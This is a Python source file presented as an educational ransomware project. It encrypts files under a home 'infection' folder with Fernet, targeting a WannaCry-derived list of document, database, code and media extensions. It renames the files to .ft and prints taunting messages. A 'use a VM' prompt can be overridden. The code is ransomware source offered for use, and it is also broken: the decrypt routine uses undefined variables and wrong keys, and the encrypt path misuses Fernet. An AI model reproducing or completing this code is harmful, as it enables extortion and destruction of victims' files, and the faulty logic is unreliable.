import argparse
import os
import sys
from pathlib import Path
from cryptography.fernet import Fernet


MASTER_KEY_PATH = Path(".master.key")
silence = False
WANNACRY_EXTENSIONS = {
    ".der", ".pfx", ".key", ".crt", ".csr", ".p12", ".pem", ".odt", ".ott",
    ".sxw", ".stw", ".uot", ".3ds", ".max", ".3dm", ".ods", ".ots", ".sxc",
    ".stc", ".dif", ".slk", ".wb2", ".odp", ".otp", ".sxd", ".std", ".uop",
    ".odg", ".otg", ".sxm", ".mml", ".lay", ".lay6", ".asc", ".sqlite3",
    ".sqlitedb", ".sql", ".accdb", ".mdb", ".db", ".dbf", ".odb", ".frm",
    ".myd", ".myi", ".ibd", ".mdf", ".ldf", ".sln", ".suo", ".cs", ".c",
    ".cpp", ".pas", ".h", ".asm", ".js", ".cmd", ".bat", ".ps1", ".vbs",
    ".vb", ".pl", ".dip", ".dch", ".sch", ".brd", ".jsp", ".php", ".asp",
    ".rb", ".java", ".jar", ".class", ".sh", ".mp3", ".wav", ".swf", ".fla",
    ".wmv", ".mpg", ".vob", ".mpeg", ".asf", ".avi", ".mov", ".mp4", ".3gp",
    ".mkv", ".3g2", ".flv", ".wma", ".mid", ".m3u", ".m4u", ".djvu", ".svg",
    ".ai", ".psd", ".nef", ".tiff", ".tif", ".cgm", ".raw", ".gif", ".png",
    ".bmp", ".jpg", ".jpeg", ".vcd", ".iso", ".backup", ".zip", ".rar",
    ".7z", ".gz", ".tgz", ".tar", ".bak", ".tbk", ".bz2", ".PAQ", ".ARC",
    ".aes", ".gpg", ".vmx", ".vmdk", ".vdi", ".sldm", ".sldx", ".sti",
    ".sxi", ".602", ".hwp", ".snt", ".onetoc2", ".dwg", ".pdf", ".wk1",
    ".wks", ".123", ".rtf", ".csv", ".txt", ".vsdx", ".vsd", ".edb", ".eml",
    ".msg", ".ost", ".pst", ".potm", ".potx", ".ppam", ".ppsx", ".ppsm",
    ".pps", ".pot", ".pptm", ".pptx", ".ppt", ".xltm", ".xltx", ".xlc",
    ".xlm", ".xlt", ".xlw", ".xlsb", ".xlsm", ".xlsx", ".xls", ".dotx",
    ".dotm", ".dot", ".docm", ".docb", ".docx", ".doc",
}

def print_error(error_msg: str, exit_code: int = 1):
    print(f"❌ {error_msg}", file=sys.stderr)
    sys.exit(exit_code)

def print_success(success_msg: str):
    print(f"✅ {success_msg}")

def print_alert(alert_msg: str):
    print(f"⚠️  {alert_msg}", file=sys.stderr)

def reverse(pwd: str):
    with open(".master.key", "rb") as key:
        secretkey = key.read()
    if secretkey == pwd:
        for file in home_path.iterdir():
                if file.is_file():
                    if file.suffix.lower() == ".ft":
                        with open(file, "rb") as thefile:
                            contents = thefile.read()
                        content_decripted = Fernet(key).decrypt(contents)
                        with open(file, "wb") as thefile:
                            thefile.write(content_decripted)


def infect():
    key = Fernet(generate_key())
    home_path = Path.home() / "infection"
    for file in home_path.iterdir():
        if file.is_file():
            if file.suffix.lower() in WANNACRY_EXTENSIONS:
                with open(file, "rb") as thefile:
                    contents = thefile.read()
                content_encripted = Fernet(key).encrypt(contents)
                with open(file, "wb") as thefile:
                    thefile.write(content_encripted)
                if not silence:
                    print_alert(f"The {file} has been encrypted, enjoy the free day!")
                file.rename(f"{file.absolute()}.ft")

def generate_key() -> bytes:
    if MASTER_KEY_PATH.exists():
        return MASTER_KEY_PATH.read_bytes()
    master = Fernet.generate_key()
    MASTER_KEY_PATH.write_bytes(master)
    os.chmod(MASTER_KEY_PATH, 0o600)
    print(f"Key: {master}")
    return master

def main():
    global silence
    parser = argparse.ArgumentParser(description="Basic ransomware EDUCATIONAL project")
    parser.add_argument('-o', '-override', action='store_true', help="Override the safety check of enviroment")
    parser.add_argument('-v', '-version', action='version', version='%(prog)s 1.0')
    parser.add_argument('-r', '-reverse', type=str, metavar="KEY", help='Key for decrypt')
    parser.add_argument('-s', '-silence', action='store_true' ,help="Silence the files encrypted during the process")
    args = parser.parse_args()

    silence = args.s
    if args.o == False:
        print_alert("Are you sure you are in a safe enviroment? [y,N]")
        try:
            answer = "N"
            answer = input("> ")
        except EOFError:
            print(file=sys.stderr)
            print_error("Operation cancelled with CTRL-D")
        if not answer.lower().strip() == "y":
            print_error("Use a VM!!!")
    if not args.r:
        infect()
    else:
        reverse()
        print_success("All done.")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(file=sys.stderr)
        print_error("Interrupted with CTRL-C", 130)

